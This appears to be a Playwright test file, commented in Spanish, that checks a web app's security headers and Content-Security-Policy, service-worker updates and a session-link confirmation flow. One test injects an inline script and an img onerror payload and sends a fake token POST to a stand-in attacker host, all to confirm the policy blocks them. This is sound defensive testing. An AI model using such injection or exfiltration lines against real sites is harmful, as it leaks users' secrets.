/**
 * Los encabezados de vercel.json protegen sin romper nada: ninguna pantalla
 * intenta algo que la política bloquea, y lo que no es de la app no se ejecuta.
 */
import { expect, test, type BrowserContext, type Page } from '@playwright/test'
import { appendFileSync } from 'node:fs'
import { join } from 'node:path'
import { buildFixtures } from './fixtures/data'
import { mockSession, SESSION_STORAGE_KEY } from './fixtures/session'
import { installMocks, newLog } from './mock'
import { ROOT } from './paths'
import { ROUTES } from './routes'

const SURVEY = '/e/18b0g9ptq3'
const FONT_CSS = "@font-face{font-family:Archivo;src:url(https://fonts.gstatic.com/s/archivo/x.woff2) format('woff2')}"

/** Guarda en la página cada bloqueo de la política, desde antes del primer script. */
async function watchViolations(page: Page) {
  await page.addInitScript(() => {
    const seen: string[] = []
    Object.assign(window, { __violations: seen })
    document.addEventListener('securitypolicyviolation', (e) => {
      seen.push(`${e.effectiveDirective} ${e.blockedURI} ${e.sourceFile}:${e.lineNumber}`)
    })
  })
}

const violations = (page: Page) => page.evaluate(() => (window as unknown as { __violations: string[] }).__violations)

/** Letra falsa: la prueba no sale a internet, pero la política sí la evalúa. */
async function fakeFonts(target: Page | BrowserContext) {
  await target.route('https://fonts.googleapis.com/**', (r) =>
    r.fulfill({ contentType: 'text/css', headers: { 'access-control-allow-origin': '*' }, body: FONT_CSS }),
  )
  await target.route('https://fonts.gstatic.com/**', (r) =>
    r.fulfill({ contentType: 'font/woff2', headers: { 'access-control-allow-origin': '*' }, body: '' }),
  )
}

test.describe('screens', () => {
  test.use({ serviceWorkers: 'block' })

  for (const route of ROUTES) {
    test(`${route.slug} works with the security policy`, async ({ page }) => {
      const tables = buildFixtures({ onboarded: !route.notOnboarded })
      await installMocks(page, tables, newLog())
      await fakeFonts(page)
      await watchViolations(page)
      if (!route.loggedOut) {
        await page.addInitScript(
          ({ key, session, draft }) => {
            localStorage.setItem(key, JSON.stringify(session))
            if (draft) sessionStorage.setItem('logralo.wizard-draft-v2', JSON.stringify(draft))
          },
          { key: SESSION_STORAGE_KEY, session: mockSession(), draft: route.wizardDraft },
        )
      }
      const response = await page.goto(route.url(tables))
      expect(response!.headers()['content-security-policy']).toContain("default-src 'self'")
      await expect(page.locator('#root > *').first()).toBeVisible()
      await page.waitForLoadState('networkidle')
      // El script del <head> corrió: su huella coincide con la de la política.
      await expect(page.locator('html')).toHaveAttribute('data-theme', /claro|oscuro/)
      expect(await violations(page)).toEqual([])
    })
  }
})

for (const name of ['encuesta', 'resultados']) {
  test(`the ${name} page works with the security policy`, async ({ page }) => {
    await fakeFonts(page)
    await watchViolations(page)
    await page.goto(`${SURVEY}/${name}.html`)
    await page.waitForLoadState('networkidle')
    await expect(page.locator('h1').first()).toBeVisible()
    expect(await violations(page)).toEqual([])
  })
}

test('code and connections that are not from the app are blocked', async ({ page }) => {
  await installMocks(page, buildFixtures({ onboarded: true }), newLog())
  await fakeFonts(page)
  await page.goto('/')
  const result = await page.evaluate(async () => {
    const w = window as unknown as { injected?: boolean }
    const script = document.createElement('script')
    script.textContent = 'window.injected = true'
    document.body.append(script)
    const host = document.createElement('div')
    host.innerHTML = '<img src="/no-existe.png" onerror="window.injected = true">'
    document.body.append(host)
    const blocked: string[] = []
    document.addEventListener('securitypolicyviolation', (e) => blocked.push(`${e.effectiveDirective} ${e.blockedURI}`))
    await fetch('https://evil.example/robo', { method: 'POST', body: 'token' }).catch(() => {})
    await fetch('https://otro-proyecto.supabase.co/rest/v1/x').catch(() => {})
    await new Promise((r) => setTimeout(r, 300))
    return { injected: w.injected ?? false, blocked }
  })
  expect(result.injected).toBe(false)
  expect(result.blocked.join('\n')).toContain('connect-src https://evil.example')
  expect(result.blocked.join('\n')).toContain('connect-src https://otro-proyecto.supabase.co')
})

test('every page answers with the hardening headers', async ({ request }) => {
  for (const path of ['/', '/calendario', `${SURVEY}/encuesta.html`]) {
    const h = (await request.get(path)).headers()
    expect(h['content-security-policy'], path).toContain("frame-ancestors 'none'")
    expect(h['content-security-policy'], path).toMatch(/script-src 'self'(?! 'unsafe-inline')/)
    expect(h['x-content-type-options'], path).toBe('nosniff')
    expect(h['x-frame-options'], path).toBe('DENY')
    expect(h['referrer-policy'], path).toBe('strict-origin-when-cross-origin')
    expect(h['permissions-policy'], path).toContain('geolocation=()')
  }
})

// La política de sw.js también limita lo que el service worker descarga.
test('the service worker installs and can still fetch the fonts', async ({ context, page }) => {
  await fakeFonts(context)
  await page.goto('/')
  await page.evaluate(() => navigator.serviceWorker.ready.then(() => undefined))
  await page.waitForFunction(() => navigator.serviceWorker.controller !== null)
  const fontsCss = await page.evaluate(() =>
    fetch('https://fonts.googleapis.com/css2?family=Archivo').then((res) => res.text()),
  )
  expect(fontsCss).toContain('Archivo')
  await expect.poll(() => page.evaluate(() => caches.has('fonts-css'))).toBe(true)
})

test('a new version waits for unfinished text and applies once the app is left', async ({ playwright, baseURL }) => {
  // Sin internet por resolución de nombres: interceptar peticiones deja al service worker sin ceder el turno.
  const browser = await playwright.chromium.launch({
    args: ['--host-resolver-rules=MAP fonts.googleapis.com ~NOTFOUND, MAP fonts.gstatic.com ~NOTFOUND'],
  })
  const page = await browser.newPage({ baseURL })
  // Cortadas y no simuladas: una respuesta interceptada deja ocupado al service worker y no cede el turno.
  await page.addInitScript(() => {
    let state = 'visible'
    Object.defineProperty(document, 'visibilityState', { get: () => state })
    Object.assign(window, {
      __leave: () => ((state = 'hidden'), document.dispatchEvent(new Event('visibilitychange'))),
    })
  })
  await page.goto('/')
  await page.waitForFunction(() => navigator.serviceWorker.controller !== null)
  await page.reload()
  const loadedAt = () => page.evaluate(() => performance.timeOrigin)
  const leave = () => page.evaluate(() => (window as unknown as { __leave: () => void }).__leave())
  const before = await loadedAt()

  await page.getByLabel('Email').fill('a medias')
  appendFileSync(join(ROOT, 'test-results/security-dist/sw.js'), '\n// nueva versión')
  await page.evaluate(async () => {
    const registration = (await navigator.serviceWorker.getRegistration())!
    await registration.update()
  })
  const waiting = () => page.evaluate(async () => (await navigator.serviceWorker.getRegistration())?.waiting?.state)
  await expect.poll(waiting).toBe('installed')
  await leave()
  await page.waitForTimeout(500)
  expect(await loadedAt()).toBe(before)

  await page.getByLabel('Email').fill('')
  await leave()
  await expect.poll(() => loadedAt().catch(() => before), { timeout: 8_000 }).not.toBe(before)
  await browser.close()
})

test('a session that arrives in a link is shown only after confirming the account', async ({ page }) => {
  await installMocks(page, buildFixtures({ onboarded: true }), newLog())
  await fakeFonts(page)
  const session = mockSession()
  const hash = new URLSearchParams({
    access_token: session.access_token,
    refresh_token: session.refresh_token,
    expires_in: '3600',
    token_type: 'bearer',
    type: 'signup',
  })
  await page.goto(`/#${hash}`)
  const question = page.getByRole('heading', { name: '¿Es tu cuenta?' })
  await expect(question).toBeVisible()
  await page.reload()
  await expect(question).toBeVisible()
  await page.getByRole('button', { name: 'Sí, es mía' }).click()
  await expect(question).toBeHidden()
  await page.reload()
  await page.waitForLoadState('networkidle')
  await expect(question).toBeHidden()
})
